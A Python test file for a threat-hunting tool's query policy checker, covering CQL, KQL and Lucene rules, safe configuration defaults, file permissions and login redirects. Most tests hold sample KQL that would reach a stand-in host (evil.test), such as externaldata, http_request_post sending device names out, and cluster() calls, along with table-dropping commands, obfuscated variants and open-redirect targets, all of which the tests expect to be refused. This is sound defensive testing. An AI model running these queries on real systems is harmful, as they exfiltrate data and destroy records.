"""Query rules per language, and safe defaults for files, start-up and login."""
from __future__ import annotations

import os
import subprocess
import sys

import pytest
from fastapi.testclient import TestClient

from app.policy import check_query

CQL, KQL, LUCENE = "crowdstrike_cql", "defender_kql", "elastic_query_string"


@pytest.mark.parametrize("language,query", [
    (CQL, '#event_simpleName=ProcessRollup2 | replace("a", with="b", field=CommandLine)'), (CQL, "x=1 | drop([a, b])"), (CQL, "x=1 | collect([a])"),
    (CQL, 'CommandLine=/| delete/ | head(5)'), (CQL, 'CommandLine="cmd | kill 4; drop table"'),
    (KQL, 'DeviceProcessEvents | where ProcessCommandLine has "| delete shadows; drop"'), (KQL, "DeviceEvents // | delete old\n| take 5"),
    (KQL, 'DeviceNetworkEvents | where RemoteUrl == "http://evil.test/x" | take 5'), (KQL, "let n = 5; DeviceInfo | take n"),
    (LUCENE, "update AND process.name:powershell.exe"),
])
def test_reading_queries_are_allowed(language, query):
    assert check_query(query, language=language)["allowed"], check_query(query, language=language)["violations"]


@pytest.mark.parametrize("query", [
    'externaldata(x:string)["https://evil.test/?q=1"]', 'DeviceInfo | join (externaldata (x:string) [@"https://evil.test"]) on x',
    'evaluate http_request("https://evil.test")', "DeviceInfo | evaluate http_request_post(strcat('https://evil.test/', DeviceName))",
    'DeviceInfo | where a == @"c:\\" | evaluate http_request("https://evil.test")', "T | evaluate python(typeof(*), 'x')", "T | evaluate r(typeof(*), 'x')",
    "evaluate sql_request('Server=evil', 'select 1')", 'cluster("https://evil.test").database("d").T', "cluster(strcat('evil','.test')).database('d').T",
    ".drop table T", "T | take 1; .set-or-append X <| T", "EXTERNALDATA (x:string)['u']", "externaldata/**/(x:string)['u']",
])
def test_kql_that_reaches_out_or_manages_is_refused(query):
    assert not check_query(query, language=KQL)["allowed"]
    assert not check_query(query)["allowed"]


@pytest.mark.parametrize("language", [CQL, KQL, None])
@pytest.mark.parametrize("query", ["x=1 | runscript(name=y)", "x=1 | rtr y", "x | delete", "x | outputlookup y", "drop table x", "x; delete from y"])
def test_write_commands_stay_refused(language, query):
    assert not check_query(query, language=language)["allowed"]


def test_unknown_language_gets_every_rule():
    assert not check_query("x | replace a b")["allowed"] and not check_query('x | drop(["a"])', language="new_one")["allowed"]


def start(tmp_path, code="import app.config", **env):
    return subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, cwd=os.getcwd(),
                          env={**os.environ, "VOLK_DATA_DIR": str(tmp_path / "data"), **env}, timeout=60)


@pytest.mark.parametrize("mode,expected", [("read_only", "read_only"), ("", "read_only"), (" READ_ONLY ", "read_only"), ("response_enabled", "response_enabled"), ("rw", "read_only")])
def test_execution_mode_is_configurable_with_safe_fallback(tmp_path, mode, expected):
    out = start(tmp_path, "from app.config import settings; print(settings.execution_mode)", VOLK_EXECUTION_MODE=mode)
    assert out.returncode == 0, out.stderr
    assert out.stdout.strip() == expected


def test_response_enabled_mode_is_reported_by_healthz(tmp_path):
    code = (
        "from fastapi.testclient import TestClient\n"
        "from app.db import Store\n"
        "from app.main import create_app\n"
        "from app.seed import ensure_defaults\n"
        "s = Store(); ensure_defaults(s)\n"
        "c = TestClient(create_app(s))\n"
        "print(c.get('/healthz').json()['execution_mode'])\n"
    )
    out = start(tmp_path, code, VOLK_EXECUTION_MODE="response_enabled")
    assert out.returncode == 0, out.stderr
    assert out.stdout.strip().splitlines()[-1] == "response_enabled"


def test_data_is_private_to_the_user(tmp_path):
    data = tmp_path / "data"
    data.mkdir(mode=0o755)
    (data / "volk.db").touch(mode=0o644)
    old = os.umask(0o022)
    try:
        out = start(tmp_path, "from app.db import Store; s = Store(); s.audit('a', 'b')\n"
                    "import os\nwith s.connect() as c:\n    c.execute('SELECT 1 FROM audit_log')\n"
                    "    print({f.name: oct(f.stat().st_mode & 0o777) for f in s.path.parent.iterdir() if f.is_file()})")
    finally:
        os.umask(old)
    assert out.returncode == 0, out.stderr
    assert oct(data.stat().st_mode & 0o777) == "0o700"
    modes = eval(out.stdout)  # noqa: S307 - our own output
    assert "volk.db" in modes and set(modes.values()) == {"0o600"}


@pytest.mark.parametrize("target", ["//evil.test", "/\\evil.test", "\\\\evil.test", "https://evil.test", "/\t/evil.test", "/\n/evil.test", "evil.test", ""])
def test_login_never_leaves_volk(client, target):
    out = client.post("/login", data={"password": "", "next": target}, follow_redirects=False)
    assert out.headers["location"] == "/"
    assert "evil.test" not in client.get("/login", params={"next": target}).text


def test_login_returns_to_the_page(client):
    out = client.post("/login", data={"password": "", "next": "/hunts?view=lead"}, follow_redirects=False)
    assert out.headers["location"] == "/hunts?view=lead"


@pytest.mark.parametrize("query", [
    "T | evaluate http_request //c\n('https://e')", "T | evaluate //c\n python(typeof(*), 'x')", "cluster //c\n('e').database('d').T", "T | evaluate infer_storage_schema(x)",
    "T | evaluate ai_chat_completion(x)", "workspace('o').T", "app('o').T", "arg('').Resources", "T | invoke Stored()", "T | where p == @'C:\\' | evaluate python(x) // '",
    "T | where p == ```it's``` | evaluate python(x) // '",
])
def test_kql_tricks_are_refused(query):
    assert not check_query(query, language=KQL)["allowed"]


@pytest.mark.parametrize("query", ["T | where Cmd has 'http_request(' and Cmd has 'cluster('", "T | evaluate bag_unpack(Extra)", "T | evaluate hint.distribution=per_node autocluster()", "T | invoke FileProfile('SHA1', 100)"])
def test_kql_analysis_is_allowed(query):
    assert check_query(query, language=KQL)["allowed"]
